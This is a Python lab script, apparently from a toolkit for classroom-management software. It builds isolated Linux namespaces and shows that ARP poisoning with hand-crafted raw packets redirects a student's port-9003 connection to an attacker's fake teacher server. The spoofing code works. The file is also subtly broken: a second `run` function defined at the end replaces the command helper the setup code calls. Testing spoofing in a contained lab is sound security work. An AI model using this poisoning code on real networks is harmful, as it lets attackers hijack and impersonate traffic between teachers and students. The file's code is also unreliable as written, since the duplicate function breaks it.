#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""arp_lab_test.py — 真实二层 ARP 劫持可行性实验（无需 scapy）

在单机 Linux（root + iproute2）上搭建三个 network namespace：
    arpT (教师) -- veth -- br0 -- veth -- arpV (学生) -- veth -- arpA (攻击者)

目的：验证“学生按配置里的教师 IP 连接 9003”时，攻击者只需在二层投毒
（把学生 ARP 缓存中的教师 IP 映射到攻击者 MAC），即可让学生的 TCP 连接
落到攻击者自建的伪教师端，而真教师端完全收不到连接。

实验分三段：baseline（正常直连教师）→ poison（ARP 投毒）→ restore（恢复）。
每段都记录受害者 ARP 表、教师/攻击者两侧是否收到连接、以及收发的 9003 帧。

用法（root）：
    python3 tools/arp_lab_test.py --out /tmp/arp_lab.json
    python3 tools/arp_lab_test.py --keep        # 保留 netns 供人工检查
"""

import argparse
import json
import os
import shutil
import signal
import socket
import struct
import subprocess
import sys
import tempfile
import time

from oseasy_toolkit.reporting.log import CallbackLog

# ---------------------------------------------------------------- 实验拓扑参数
BR = "arplab0"
NS_A = "arplab-a"   # attacker
NS_V = "arplab-v"   # victim / student
NS_T = "arplab-t"   # teacher

MAC_A = "02:00:00:00:00:0a"
MAC_V = "02:00:00:00:00:0b"
MAC_T = "02:00:00:00:00:0c"

IP_TEACHER = "10.13.0.200"
IP_VICTIM = "10.13.0.57"
IP_ATTACKER = "10.13.0.66"
PREFIX = 24
PORT = 9003


def run(cmd, check=True, capture=True):
    """跑一条命令；check=False 时只返回 CompletedProcess。"""
    p = subprocess.run(cmd, shell=isinstance(cmd, str),
                       stdout=subprocess.PIPE if capture else None,
                       stderr=subprocess.PIPE if capture else None,
                       text=True)
    if check and p.returncode != 0:
        raise RuntimeError("command failed (%d): %s\n%s" % (
            p.returncode, cmd, (p.stderr or "").strip()))
    return p


def ip(*args, ns=None, check=True):
    cmd = ["ip"]
    if ns:
        cmd += ["netns", "exec", ns, "ip"]
    cmd += list(args)
    return run(cmd, check=check)


def cleanup(keep=False):
    for ns in (NS_A, NS_V, NS_T):
        run(["ip", "netns", "delete", ns], check=False)
    run(["ip", "link", "del", BR], check=False)
    for n in ("a-host", "v-host", "t-host", "a-ns", "v-ns", "t-ns"):
        run(["ip", "link", "del", "arplab-" + n], check=False)


def setup():
    cleanup()
    # L2 汇聚：bridge + 三对 veth
    run(["ip", "link", "add", BR, "type", "bridge"])
    run(["ip", "link", "set", BR, "up"])
    plan = {NS_A: MAC_A, NS_V: MAC_V, NS_T: MAC_T}
    for ns, mac in plan.items():
        run(["ip", "netns", "add", ns])
        run(["ip", "link", "add", ns + "-host", "type", "veth",
             "peer", "name", ns + "-ns"])
        run(["ip", "link", "set", ns + "-host", "master", BR])
        run(["ip", "link", "set", ns + "-host", "up"])
        run(["ip", "link", "set", ns + "-ns", "netns", ns])
        ip("link", "set", "dev", ns + "-ns", "address", mac, ns=ns)
        ip("link", "set", "dev", ns + "-ns", "up", ns=ns)
        ip("link", "set", "dev", "lo", "up", ns=ns)
        ip("addr", "add", "10.13.0.%d/%d" % (
            200 if ns == NS_T else (57 if ns == NS_V else 66), PREFIX),
           "dev", ns + "-ns", ns=ns)
    # 关掉 rp_filter，避免教学实验被反向路径检查干扰
    for ns in plan:
        run(["ip", "netns", "exec", ns, "sysctl", "-qw",
             "net.ipv4.conf.all.rp_filter=0"], check=False)
        run(["ip", "netns", "exec", ns, "sysctl", "-qw",
             "net.ipv4.conf.default.rp_filter=0"], check=False)
        run(["ip", "netns", "exec", ns, "sysctl", "-qw",
             "net.ipv4.ip_forward=0"], check=False)


# ---------------------------------------------------------------- 小型辅助脚本
SERVER_SNIPPET = r'''
import json, socket, struct, sys, time
out, label, port = sys.argv[1], sys.argv[2], int(sys.argv[3])
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("0.0.0.0", port))
s.listen(4)
s.settimeout(8.0)
res = {"label": label, "listening": True, "connections": []}
try:
    while True:
        try:
            c, peer = s.accept()
        except socket.timeout:
            break
        c.settimeout(3.0)
        try:
            data = c.recv(4096)
        except socket.timeout:
            data = b""
        # 回一个 9003 帧：cmd=45，payload 为 JSON
        payload = b'{"arp_lab":"reply-from-' + label.encode() + b'"}'
        frame = struct.pack("<IIIII", 16 + len(payload), 45, 0, 0, len(payload)) + payload
        try:
            c.sendall(frame)
        except OSError:
            pass
        res["connections"].append({
            "peer": "%s:%d" % peer[:2],
            "rx_len": len(data),
            "rx_hex": data.hex(),
        })
        c.close()
finally:
    s.close()
    with open(out, "w") as f:
        json.dump(res, f)
'''

CLIENT_SNIPPET = r'''
import json, socket, struct, sys
out, target, label = sys.argv[1], sys.argv[2], sys.argv[3]
host, port = target.rsplit(":", 1)
port = int(port)
payload = b"ARP-LAB-STUDENT-CMD6-" + label.encode()
frame = struct.pack("<IIIII", 16 + len(payload), 6, 0, 0, 0) + payload
res = {"label": label, "target": target, "connected": False}
try:
    s = socket.create_connection((host, port), timeout=5.0)
    s.settimeout(5.0)
    res["connected"] = True
    res["local"] = "%s:%d" % s.getsockname()[:2]
    s.sendall(frame)
    data = b""
    while len(data) < 20:
        chunk = s.recv(4096)
        if not chunk:
            break
        data += chunk
    res["rx_len"] = len(data)
    res["rx_hex"] = data.hex()
    if len(data) >= 20:
        flen, cmd = struct.unpack("<II", data[:8])
        res["rx_frame_len"] = flen
        res["rx_cmd"] = cmd
    s.close()
except OSError as exc:
    res["error"] = "%s: %s" % (type(exc).__name__, exc)
with open(out, "w") as f:
    json.dump(res, f)
'''


def write_helpers(tmpdir):
    sp = os.path.join(tmpdir, "srv.py")
    cp = os.path.join(tmpdir, "cli.py")
    with open(sp, "w") as f:
        f.write(SERVER_SNIPPET)
    with open(cp, "w") as f:
        f.write(CLIENT_SNIPPET)
    return sp, cp


def start_server(helper, ns, out, label):
    return subprocess.Popen(
        ["ip", "netns", "exec", ns, sys.executable, helper, out, label, str(PORT)],
        stdout=subprocess.DEVNULL, stderr=subprocess.PIPE, text=True)


def run_client(helper, ns, out, label, target="%s:%d" % (IP_TEACHER, PORT)):
    run(["ip", "netns", "exec", ns, sys.executable, helper, out, target, label])
    with open(out) as f:
        return json.load(f)


# ---------------------------------------------------------------- ARP 投毒
def _arp_packet(eth_dst, eth_src, op, sha, spa, tha, tpa):
    eth = struct.pack("!6s6sH", eth_dst, eth_src, 0x0806)
    arp = struct.pack("!HHBBH6s4s6s4s", 1, 0x0800, 6, 4, op,
                      sha, socket.inet_aton(spa), tha, socket.inet_aton(tpa))
    return eth + arp


def send_arp(ns, iface, eth_dst, eth_src, sha, spa, tha, tpa, count=5, gap=0.2):
    """在指定 netns 内用 AF_PACKET 发 ARP（不需要 scapy）。"""
    script = (
        "import socket,struct,sys,time\n"
        "pkt=bytes.fromhex(sys.argv[1])\n"
        "s=socket.socket(socket.AF_PACKET,socket.SOCK_RAW)\n"
        "s.bind((sys.argv[2],0))\n"
        "for _ in range(%d):\n"
        "    s.send(pkt); time.sleep(%f)\n" % (count, gap)
    )
    pkt = _arp_packet(eth_dst, eth_src, 2, sha, spa, tha, tpa).hex()
    run(["ip", "netns", "exec", ns, sys.executable, "-c", script, pkt, iface])


def arp_table(ns, target=IP_TEACHER):
    p = ip("neigh", "show", target, ns=ns, check=False)
    return (p.stdout or "").strip()


def mac_of_ns(ns):
    """读取 ns 内接口 MAC（用于校验）。"""
    p = ip("link", "show", ns + "-ns", ns=ns, check=False)
    for line in (p.stdout or "").splitlines():
        if "link/ether" in line:
            return line.split("link/ether")[1].split()[0]
    return "?"


def do_arp_poison():
    # 攻击者直接占用（别名）教师 IP，这样它才是真正的“伪教师端”，
    # 而不是做三层转发把包转给真教师。
    ip("addr", "add", IP_TEACHER + "/" + str(PREFIX),
       "dev", NS_A + "-ns", ns=NS_A, check=False)
    send_arp(NS_A, NS_A + "-ns",
             eth_dst=bytes.fromhex(MAC_V.replace(":", "")),
             eth_src=bytes.fromhex(MAC_A.replace(":", "")),
             sha=bytes.fromhex(MAC_A.replace(":", "")),
             spa=IP_TEACHER,
             tha=bytes.fromhex(MAC_V.replace(":", "")),
             tpa=IP_VICTIM)


def do_arp_restore():
    ip("addr", "del", IP_TEACHER + "/" + str(PREFIX),
       "dev", NS_A + "-ns", ns=NS_A, check=False)
    send_arp(NS_A, NS_A + "-ns",
             eth_dst=bytes.fromhex(MAC_V.replace(":", "")),
             eth_src=bytes.fromhex(MAC_A.replace(":", "")),
             sha=bytes.fromhex(MAC_T.replace(":", "")),
             spa=IP_TEACHER,
             tha=bytes.fromhex(MAC_V.replace(":", "")),
             tpa=IP_VICTIM)


# ---------------------------------------------------------------- 主流程
def main(argv=None, on_log=None):
    """跑完整实验并返回退出码；on_log(text, tag) 缺省由 CallbackLog 打到 stdout。"""
    log = CallbackLog(on_log)
    ap = argparse.ArgumentParser(prog="oseasy arp-lab")
    ap.add_argument("--out", default="/tmp/arp_lab.json")
    ap.add_argument("--keep", action="store_true",
                    help="实验结束后保留 netns（便于排查）")
    args = ap.parse_args(argv)

    if os.geteuid() != 0:
        log("需要 root（创建 netns / AF_PACKET）", "err")
        return 2
    if not shutil.which("ip"):
        log("缺少 iproute2", "err")
        return 2

    tmpdir = tempfile.mkdtemp(prefix="arplab-")
    srv, cli = write_helpers(tmpdir)
    result = {"phases": [], "topology": {
        "teacher": {"ns": NS_T, "ip": IP_TEACHER, "mac": MAC_T},
        "victim": {"ns": NS_V, "ip": IP_VICTIM, "mac": MAC_V},
        "attacker": {"ns": NS_A, "ip": IP_ATTACKER, "mac": MAC_A},
        "port": PORT,
    }}
    procs = []
    try:
        setup()
        result["topology"]["macs_seen"] = {
            "attacker": mac_of_ns(NS_A), "victim": mac_of_ns(NS_V),
            "teacher": mac_of_ns(NS_T)}
        log("[+] 拓扑就绪: A=%s V=%s T=%s" % (
            mac_of_ns(NS_A), mac_of_ns(NS_V), mac_of_ns(NS_T)))

        def phase(name, action):
            """起教师端+攻击者端服务器 → 执行 action → 汇总两侧收包。"""
            t_out = os.path.join(tmpdir, "teacher_%s.json" % name)
            a_out = os.path.join(tmpdir, "attacker_%s.json" % name)
            procs.append(start_server(srv, NS_T, t_out, "teacher"))
            procs.append(start_server(srv, NS_A, a_out, "attacker"))
            time.sleep(0.8)
            entry = {"phase": name}
            entry["action"] = action()
            entry["victim_arp"] = arp_table(NS_V)
            # 等两台服务器收尾（它们有 8 s accept 超时）
            for p in procs[-2:]:
                try:
                    p.wait(timeout=12)
                except subprocess.TimeoutExpired:
                    p.kill()
            for key, path in (("teacher", t_out), ("attacker", a_out)):
                if os.path.exists(path):
                    with open(path) as f:
                        entry[key] = json.load(f)
                else:
                    entry[key] = {"error": "no result file"}
            result["phases"].append(entry)
            log("[%s] victim_arp=%r teacher_conn=%d attacker_conn=%d" % (
                name, entry["victim_arp"],
                len((entry["teacher"] or {}).get("connections", [])),
                len((entry["attacker"] or {}).get("connections", []))))

        # 1) baseline：受害者正常连教师 IP
        c1 = os.path.join(tmpdir, "client_baseline.json")
        phase("baseline",
              lambda: run_client(cli, NS_V, c1, "baseline"))

        # 2) poison：投毒后受害者再连同一个教师 IP
        do_arp_poison()
        time.sleep(0.5)
        c2 = os.path.join(tmpdir, "client_poison.json")
        phase("poison",
              lambda: run_client(cli, NS_V, c2, "poison"))

        # 3) restore：恢复正确映射后应回到教师端
        do_arp_restore()
        time.sleep(0.5)
        c3 = os.path.join(tmpdir, "client_restore.json")
        phase("restore",
              lambda: run_client(cli, NS_V, c3, "restore"))

        # 判定
        def conns(entry, side):
            return (entry.get(side) or {}).get("connections") or []

        base, pois, rest = result["phases"]
        def reply_tag(entry):
            hx = (entry.get("action") or {}).get("rx_hex") or ""
            try:
                raw = bytes.fromhex(hx)
                return raw[20:].decode("utf-8", "replace")
            except ValueError:
                return ""

        checks = {
            "baseline_hits_teacher": len(conns(base, "teacher")) == 1
            and len(conns(base, "attacker")) == 0,
            "baseline_reply_from_teacher": "reply-from-teacher" in reply_tag(base),
            "poison_hits_attacker": len(conns(pois, "attacker")) == 1
            and len(conns(pois, "teacher")) == 0,
            "poison_reply_from_attacker": "reply-from-attacker" in reply_tag(pois),
            "restore_hits_teacher": len(conns(rest, "teacher")) == 1
            and len(conns(rest, "attacker")) == 0,
            "restore_reply_from_teacher": "reply-from-teacher" in reply_tag(rest),
            "victim_arp_changed_by_poison": MAC_A in (pois["victim_arp"] or ""),
            "victim_arp_restored": MAC_T in (rest["victim_arp"] or ""),
        }
        result["checks"] = checks
        result["verdict"] = "PASS" if all(checks.values()) else "FAIL"
        log("[=] checks: %s" % json.dumps(checks, ensure_ascii=False))
        log("[=] verdict: %s" % result["verdict"])
    finally:
        for p in procs:
            if p.poll() is None:
                p.kill()
        if not args.keep:
            cleanup()
        with open(args.out, "w") as f:
            json.dump(result, f, ensure_ascii=False, indent=2)
    log("[=] 结果写入 %s" % args.out)
    return 0 if result.get("verdict") == "PASS" else 1


def run(out_path="/tmp/arp_lab.json", keep=False, on_log=None):
    """Library entry: run the full netns lab and return the exit code."""
    argv = ["--out", out_path]
    if keep:
        argv.append("--keep")
    return main(argv, on_log=on_log)


if __name__ == "__main__":
    sys.exit(main())